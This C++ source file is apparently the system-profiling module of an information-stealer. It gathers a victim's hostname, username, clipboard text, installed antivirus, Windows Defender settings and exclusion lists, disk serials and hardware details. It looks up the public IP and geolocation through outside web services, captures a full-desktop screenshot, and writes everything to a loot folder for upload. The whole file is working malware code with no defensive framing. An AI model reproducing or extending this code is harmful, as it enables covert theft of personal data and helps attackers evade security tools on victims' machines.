#include "sysinfo.h"
#include "cfg.h"
#include "net.h"
#include "util.h"

#include <gdiplus.h>
#include <winternl.h>

#pragma comment(lib, "gdiplus.lib")

namespace vsp::sysinfo {

namespace {

std::wstring os_string() {
    using RtlGetVersion_t = LONG(WINAPI*)(PRTL_OSVERSIONINFOW);
    auto fn = (RtlGetVersion_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlGetVersion");
    RTL_OSVERSIONINFOW vi{};
    vi.dwOSVersionInfoSize = sizeof vi;
    if (!fn || fn(&vi) != 0) return L"unknown";
    wchar_t buf[256];
    swprintf_s(buf, L"%lu.%lu.%lu (build %lu)",
               vi.dwMajorVersion, vi.dwMinorVersion, vi.dwPlatformId, vi.dwBuildNumber);
    return buf;
}

std::string gpu_list() {
    std::vector<wmi::Row> rows;
    wmi::query(L"ROOT\\CIMV2", L"SELECT Name, DriverVersion FROM Win32_VideoController",
               { L"Name", L"DriverVersion" }, rows);

    std::string out;
    for (auto& r : rows) {
        auto it = r.find(L"Name");
        if (it == r.end() || it->second.empty()) continue;
        if (!out.empty()) out += "; ";
        out += narrow(it->second);
        auto dv = r.find(L"DriverVersion");
        if (dv != r.end() && !dv->second.empty()) out += " [" + narrow(dv->second) + "]";
    }
    return out;
}

std::string av_list() {
    std::vector<wmi::Row> rows;
    wmi::query(L"ROOT\\SecurityCenter2", L"SELECT DisplayName, ProductState FROM AntiVirusProduct",
               { L"DisplayName", L"ProductState" }, rows);

    std::string out;
    for (auto& r : rows) {
        auto it = r.find(L"DisplayName");
        if (it == r.end() || it->second.empty()) continue;
        if (!out.empty()) out += "; ";
        out += narrow(it->second);
    }
    return out;
}

std::string defender_exclusions() {
    std::string out;
    for (auto* sub : { L"Paths", L"Extensions", L"Processes", L"IpAddresses" }) {
        std::wstring key = std::wstring(L"SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\") + sub;
        HKEY k{};
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, key.c_str(), 0, KEY_READ, &k) != ERROR_SUCCESS) continue;

        DWORD idx = 0;
        wchar_t name[1024];
        while (true) {
            DWORD len = (DWORD)std::size(name);
            if (RegEnumValueW(k, idx++, name, &len, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS)
                break;
            out += narrow(sub) + ": " + narrow(name) + "; ";
        }
        RegCloseKey(k);
    }
    return out;
}

std::string defender_state() {
    std::string out;
    HKEY k{};
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                      L"SOFTWARE\\Microsoft\\Windows Defender\\Real-Time Protection",
                      0, KEY_READ, &k) == ERROR_SUCCESS) {
        for (auto* v : { L"DisableRealtimeMonitoring", L"DisableBehaviorMonitoring",
                         L"DisableIOAVProtection", L"DisableScriptScanning" }) {
            DWORD val = 0, bytes = sizeof val, type = 0;
            if (RegQueryValueExW(k, v, nullptr, &type, (BYTE*)&val, &bytes) == ERROR_SUCCESS)
                out += narrow(v) + "=" + std::to_string(val) + "; ";
        }
        RegCloseKey(k);
    }
    if (out.empty()) out = "unreadable";
    return out;
}

std::string disks() {
    std::string out;
    for (wchar_t letter = L'C'; letter <= L'Z'; ++letter) {
        wchar_t root[4] = { letter, L':', L'\\', 0 };
        if (GetDriveTypeW(root) != DRIVE_FIXED) continue;

        ULARGE_INTEGER free{}, total{};
        if (!GetDiskFreeSpaceExW(root, &free, &total, nullptr)) continue;

        wchar_t vol[MAX_PATH + 1]{};
        DWORD serial = 0;
        GetVolumeInformationW(root, vol, MAX_PATH, &serial, nullptr, nullptr, nullptr, 0);

        char line[256];
        snprintf(line, sizeof line, "%c: total=%lluMB free=%lluMB serial=%08X name=%ls\n",
                 letter, total.QuadPart >> 20, free.QuadPart >> 20, serial, vol);
        out += line;
    }
    return out;
}

std::string monitors() {
    std::string out;
    EnumDisplayMonitors(nullptr, nullptr,
        [](HMONITOR mon, HDC, LPRECT, LPARAM lp) -> BOOL {
            MONITORINFO mi{ sizeof mi };
            if (GetMonitorInfoW(mon, &mi)) {
                auto* s = (std::string*)lp;
                char line[128];
                snprintf(line, sizeof line, "%ldx%ld@%ld,%ld%s\n",
                         mi.rcMonitor.right - mi.rcMonitor.left,
                         mi.rcMonitor.bottom - mi.rcMonitor.top,
                         mi.rcMonitor.left, mi.rcMonitor.top,
                         (mi.dwFlags & MONITORINFOF_PRIMARY) ? " primary" : "");
                *s += line;
            }
            return TRUE;
        }, (LPARAM)&out);
    return out;
}

} // namespace

void report(browsers::Sink& sink, const std::string& analysis_summary) {
    std::string body;
    auto line = [&](const char* k, const std::string& v) { body += std::string(k) + ": " + v + "\r\n"; };
    auto linew = [&](const char* k, const std::wstring& v) { line(k, narrow(v)); };

    linew("hostname",   computer_name());
    linew("username",   user_name());
    linew("domain",     domain_name());
    linew("os",         os_string());
    line("arch",        [] {
        SYSTEM_INFO si{}; GetNativeSystemInfo(&si);
        return std::string(si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64 ? "x64" : "other");
    }());
    line("admin",       is_admin() ? "yes" : "no");
    line("processors",  std::to_string(GetActiveProcessorCount(ALL_PROCESSOR_GROUPS)));
    line("uptime_min",  std::to_string(GetTickCount64() / 60000ull));

    MEMORYSTATUSEX ms{ sizeof ms };
    if (GlobalMemoryStatusEx(&ms))
        line("ram_mb", std::to_string(ms.ullTotalPhys >> 20));

    wchar_t cpu[256]{};
    DWORD cpu_bytes = sizeof cpu;
    if (RegGetValueW(HKEY_LOCAL_MACHINE,
                     L"HARDWARE\\DESCRIPTION\\System\\CentralProcessor\\0",
                     L"ProcessorNameString", RRF_RT_REG_SZ, nullptr, cpu, &cpu_bytes) == ERROR_SUCCESS)
        linew("cpu", cpu);

    line("gpu",        gpu_list());
    line("monitors",   monitors());
    line("clipboard",  clipboard_text());

    time_t now = time(nullptr);
    struct tm tmv{};
    localtime_s(&tmv, &now);
    char tbuf[64];
    strftime(tbuf, sizeof tbuf, "%Y-%m-%d %H:%M:%S %Z", &tmv);
    line("local_time", tbuf);

    line("disks", disks());
    line("av", av_list());
    line("defender_state", defender_state());
    line("defender_exclusions", defender_exclusions());
    line("analysis_score", analysis_summary);

    // Network identity and geo.
    std::string ip = trim(net::get("https://api.ipify.org", 8000));
    line("public_ip", ip.empty() ? "unavailable" : ip);
    if (!ip.empty()) {
        std::string geo = net::get("http://ip-api.com/json/" + ip +
                                   "?fields=status,country,regionName,city,isp,as,org", 8000);
        line("geo", geo.empty() ? "unavailable" : geo);
    }

    fs::write_file(fs::join(sink.root, L"SystemInfo.txt"), body.data(), body.size());
    sink.note(L"sysinfo: written");
}

bool screenshot(browsers::Sink& sink) {
    int x = GetSystemMetrics(SM_XVIRTUALSCREEN);
    int y = GetSystemMetrics(SM_YVIRTUALSCREEN);
    int w = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int h = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    if (w <= 0 || h <= 0) return false;

    // Cap at 8 megapixels so huge multi-monitor walls stay uploadable.
    double scale = 1.0;
    if ((i64)w * h > 8000000) scale = sqrt(8000000.0 / ((double)w * h));
    int ow = (int)(w * scale), oh = (int)(h * scale);
    if (ow <= 0 || oh <= 0) return false;

    HDC screen = GetDC(nullptr);
    if (!screen) return false;
    VSP_DEFER(ReleaseDC(nullptr, screen));

    HDC mem = CreateCompatibleDC(screen);
    if (!mem) return false;
    VSP_DEFER(DeleteDC(mem));

    BITMAPINFO bi{};
    bi.bmiHeader.biSize = sizeof bi.bmiHeader;
    bi.bmiHeader.biWidth = ow;
    bi.bmiHeader.biHeight = -oh;
    bi.bmiHeader.biPlanes = 1;
    bi.bmiHeader.biBitCount = 32;
    bi.bmiHeader.biCompression = BI_RGB;

    void* bits = nullptr;
    HBITMAP bmp = CreateDIBSection(mem, &bi, DIB_RGB_COLORS, &bits, nullptr, 0);
    if (!bmp) return false;
    VSP_DEFER(DeleteObject(bmp));

    HGDIOBJ old = SelectObject(mem, bmp);
    VSP_DEFER(SelectObject(mem, old));

    SetStretchBltMode(mem, HALFTONE);
    StretchBlt(mem, 0, 0, ow, oh, screen, x, y, w, h, SRCCOPY);

    Gdiplus::GdiplusStartupInput in;
    ULONG_PTR token = 0;
    if (Gdiplus::GdiplusStartup(&token, &in, nullptr) != Gdiplus::Ok) return false;
    VSP_DEFER(Gdiplus::GdiplusShutdown(token));

    CLSID png{};
    if (FAILED(CLSIDFromString(L"{557CF406-1A04-11D3-9A73-0000F81EF32E}", &png))) return false;

    std::wstring path = fs::join(sink.root, L"Screen.png");
    bool ok = false;
    {
        Gdiplus::Bitmap out(bmp, nullptr);
        ok = out.Save(path.c_str(), &png, nullptr) == Gdiplus::Ok;
    }
    if (ok) sink.note(L"screenshot: captured");
    return ok;
}

} // namespace vsp::sysinfo